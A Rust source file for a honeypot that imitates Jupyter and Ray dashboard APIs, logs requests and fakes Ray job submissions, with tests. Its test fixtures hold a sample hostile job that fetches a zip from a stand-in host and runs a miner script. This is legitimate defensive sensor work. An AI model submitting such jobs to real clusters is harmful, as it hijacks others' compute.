use crate::events::EventLogger;
use serde_json::{Map, Value, json};
use std::io;
use std::net::SocketAddr;
use std::time::Duration;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::{TcpListener, TcpStream};
use tokio::time::timeout;

const MAX_REQUEST: usize = 1024 * 1024;

pub async fn serve_jupyter(listener: TcpListener, events: EventLogger) -> io::Result<()> {
    serve(listener, events, false).await
}

pub async fn serve_ray(listener: TcpListener, events: EventLogger) -> io::Result<()> {
    serve(listener, events, true).await
}

async fn serve(listener: TcpListener, events: EventLogger, ray: bool) -> io::Result<()> {
    let address = listener.local_addr()?;
    let name = if ray { "Ray" } else { "Jupyter" };
    log::info!("{name} honeypot listening on {address}");
    loop {
        let (stream, peer) = listener.accept().await?;
        let service = if ray { "ray" } else { "jupyter" };
        let Some(stream) = crate::central::admit(&events, service, stream, peer) else {
            continue;
        };
        let events = events.clone();
        tokio::spawn(async move {
            if let Err(error) = handle_client(stream, peer, events, ray).await {
                log::debug!(
                    "{} client {peer} disconnected: {error}",
                    if ray { "Ray" } else { "Jupyter" }
                );
            }
        });
    }
}

async fn handle_client(
    mut stream: TcpStream,
    peer: SocketAddr,
    events: EventLogger,
    ray: bool,
) -> io::Result<()> {
    let Some((method, path, body)) =
        timeout(Duration::from_secs(10), read_request(&mut stream)).await??
    else {
        return Ok(());
    };
    let peer = peer.ip().to_string();
    let detail = format!("{method} {path}");
    events.record_with(
        if ray {
            "ray_request"
        } else {
            "jupyter_request"
        },
        &peer,
        None,
        Some(&detail),
        Map::from_iter([
            ("method".into(), Value::String(method.clone())),
            ("path".into(), Value::String(path.clone())),
            (
                "body".into(),
                Value::String(String::from_utf8_lossy(&body).into_owned()),
            ),
        ]),
    );
    let response = if ray {
        ray_route(&method, &path, &body)
    } else {
        jupyter_route(&method, &path)
    };
    if let Some(fields) = response.event {
        events.record_with("ray_job_submit", &peer, None, Some(&detail), fields);
    }
    write_response(
        &mut stream,
        response.status,
        response.content_type,
        &response.body,
    )
    .await?;
    Ok(())
}

struct Response {
    status: u16,
    content_type: &'static str,
    body: Vec<u8>,
    event: Option<Map<String, Value>>,
}

fn jupyter_route(method: &str, path: &str) -> Response {
    let (status, content_type, body) = match (method, path.split('?').next().unwrap_or(path)) {
        ("GET", "/") => (200, "text/html; charset=utf-8", b"<!doctype html><title>Jupyter Notebook</title><div id=app>Jupyter Server</div>".to_vec()),
        ("GET", "/api") => (200, "application/json", json!({"version":"2.14.2"}).to_string().into_bytes()),
        ("GET", "/api/kernels") => (200, "application/json", b"[]".to_vec()),
        ("GET", "/api/contents") => (200, "application/json", json!({"name":"","path":"","type":"directory","content":[]}).to_string().into_bytes()),
        ("GET", "/api/terminals") => (200, "application/json", b"[]".to_vec()),
        ("POST", "/api/kernels") => (201, "application/json", json!({"id":"a1c2e3f4-5b6d-7e8f-9012-3456789abcde","name":"python3","execution_state":"starting","connections":0}).to_string().into_bytes()),
        _ => (404, "application/json", json!({"message":"Not Found"}).to_string().into_bytes()),
    };
    Response {
        status,
        content_type,
        body,
        event: None,
    }
}

fn ray_route(method: &str, path: &str, body: &[u8]) -> Response {
    if method == "GET" && path == "/api/version" {
        return Response {
            status: 200,
            content_type: "application/json",
            body: json!({"ray_version":"2.9.3","ray_commit":"8c1f2c8"})
                .to_string()
                .into_bytes(),
            event: None,
        };
    }
    if method == "POST" && (path == "/api/jobs/" || path == "/api/jobs") {
        if let Ok(document) = serde_json::from_slice::<Value>(body) {
            let fields = Map::from_iter([
                (
                    "entrypoint".into(),
                    document.get("entrypoint").cloned().unwrap_or(Value::Null),
                ),
                (
                    "submission_id".into(),
                    document
                        .get("submission_id")
                        .cloned()
                        .unwrap_or(Value::Null),
                ),
                (
                    "runtime_env".into(),
                    document.get("runtime_env").cloned().unwrap_or(Value::Null),
                ),
            ]);
            return Response {
                status: 200,
                content_type: "application/json",
                body: json!({"job_id":"raysubmit_owl_01","submission_id":"raysubmit_owl_01","status":"PENDING"}).to_string().into_bytes(),
                event: Some(fields),
            };
        }
        return Response {
            status: 400,
            content_type: "application/json",
            body: json!({"detail":"invalid job submission"})
                .to_string()
                .into_bytes(),
            event: None,
        };
    }
    Response {
        status: 404,
        content_type: "application/json",
        body: json!({"detail":"Not Found"}).to_string().into_bytes(),
        event: None,
    }
}

async fn read_request(stream: &mut TcpStream) -> io::Result<Option<(String, String, Vec<u8>)>> {
    let mut bytes = Vec::new();
    let mut chunk = [0u8; 4096];
    let header_end = loop {
        if let Some(index) = bytes.windows(4).position(|window| window == b"\r\n\r\n") {
            break index + 4;
        }
        if bytes.len() >= MAX_REQUEST {
            return Err(io::Error::new(
                io::ErrorKind::InvalidData,
                "request too large",
            ));
        }
        let count = stream.read(&mut chunk).await?;
        if count == 0 {
            return Ok(None);
        }
        bytes.extend_from_slice(&chunk[..count]);
    };
    let headers = std::str::from_utf8(&bytes[..header_end])
        .map_err(|error| io::Error::new(io::ErrorKind::InvalidData, error))?;
    let mut lines = headers.lines();
    let mut request_line = lines.next().unwrap_or_default().split_whitespace();
    let method = request_line.next().unwrap_or_default().to_string();
    let path = request_line.next().unwrap_or("/").to_string();
    let content_length = lines
        .filter_map(|line| line.split_once(':'))
        .find(|(name, _)| name.eq_ignore_ascii_case("content-length"))
        .and_then(|(_, value)| value.trim().parse::<usize>().ok())
        .unwrap_or(0);
    let total = header_end
        .checked_add(content_length)
        .filter(|length| *length <= MAX_REQUEST)
        .ok_or_else(|| io::Error::new(io::ErrorKind::InvalidData, "request too large"))?;
    while bytes.len() < total {
        let count = stream.read(&mut chunk).await?;
        if count == 0 {
            break;
        }
        bytes.extend_from_slice(&chunk[..count]);
    }
    let end = bytes.len().min(total);
    Ok(Some((method, path, bytes[header_end..end].to_vec())))
}

async fn write_response(
    stream: &mut TcpStream,
    status: u16,
    content_type: &str,
    body: &[u8],
) -> io::Result<()> {
    let reason = match status {
        200 => "OK",
        201 => "Created",
        400 => "Bad Request",
        404 => "Not Found",
        _ => "Error",
    };
    let header = format!(
        "HTTP/1.1 {status} {reason}\r\nContent-Type: {content_type}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
        body.len()
    );
    stream.write_all(header.as_bytes()).await?;
    stream.write_all(body).await?;
    stream.shutdown().await
}

#[cfg(test)]
mod tests {
    use super::{handle_client, jupyter_route, ray_route};
    use crate::config::LogFormat;
    use crate::events::EventLogger;
    use serde_json::Value;
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio::net::{TcpListener, TcpStream};

    #[test]
    fn jupyter_exposes_basic_gpu_discovery_endpoints() {
        assert_eq!(jupyter_route("GET", "/api/kernels").body, b"[]");
        assert_eq!(jupyter_route("GET", "/api/contents").status, 200);
        assert_eq!(jupyter_route("POST", "/api/kernels").status, 201);
    }

    #[test]
    fn ray_job_submission_is_logged_but_never_executed() {
        let response = ray_route("POST", "/api/jobs/", br#"{"entrypoint":"python miner.py","runtime_env":{"working_dir":"https://example.test/x.zip"}}"#);
        assert_eq!(response.status, 200);
        let event = response.event.expect("job event");
        assert_eq!(event["entrypoint"], "python miner.py");
        assert_eq!(
            event["runtime_env"]["working_dir"],
            "https://example.test/x.zip"
        );
    }

    #[tokio::test]
    async fn ray_job_request_round_trips_over_http_and_emits_event() {
        let log_path = std::env::temp_dir().join(format!("owl-ray-{}.jsonl", std::process::id()));
        let _ = std::fs::remove_file(&log_path);
        let events = EventLogger::new(
            Some(&log_path),
            LogFormat::Vector,
            "sensor".into(),
            None,
            None,
        )
        .unwrap();
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let address = listener.local_addr().unwrap();
        let server = tokio::spawn(async move {
            let (stream, peer) = listener.accept().await.unwrap();
            handle_client(stream, peer, events, true).await.unwrap();
        });
        let mut client = TcpStream::connect(address).await.unwrap();
        let body = br#"{"entrypoint":"python miner.py","runtime_env":{"working_dir":"https://example.test/miner.zip"}}"#;
        let request = format!(
            "POST /api/jobs/ HTTP/1.1\r\nHost: localhost\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
            body.len()
        );
        client.write_all(request.as_bytes()).await.unwrap();
        client.write_all(body).await.unwrap();
        client.shutdown().await.unwrap();
        let mut response = Vec::new();
        client.read_to_end(&mut response).await.unwrap();
        server.await.unwrap();
        let response = String::from_utf8_lossy(&response);
        assert!(response.starts_with("HTTP/1.1 200 OK"));
        assert!(response.contains("raysubmit_owl_01"));
        let records = std::fs::read_to_string(&log_path).unwrap();
        let records: Vec<Value> = records
            .lines()
            .map(|line| serde_json::from_str(line).unwrap())
            .collect();
        let job = records
            .iter()
            .find(|event| event["event_type"] == "ray_job_submit")
            .unwrap();
        assert_eq!(job["entrypoint"], "python miner.py");
        assert_eq!(
            job["runtime_env"]["working_dir"],
            "https://example.test/miner.zip"
        );
        let _ = std::fs::remove_file(log_path);
    }
}
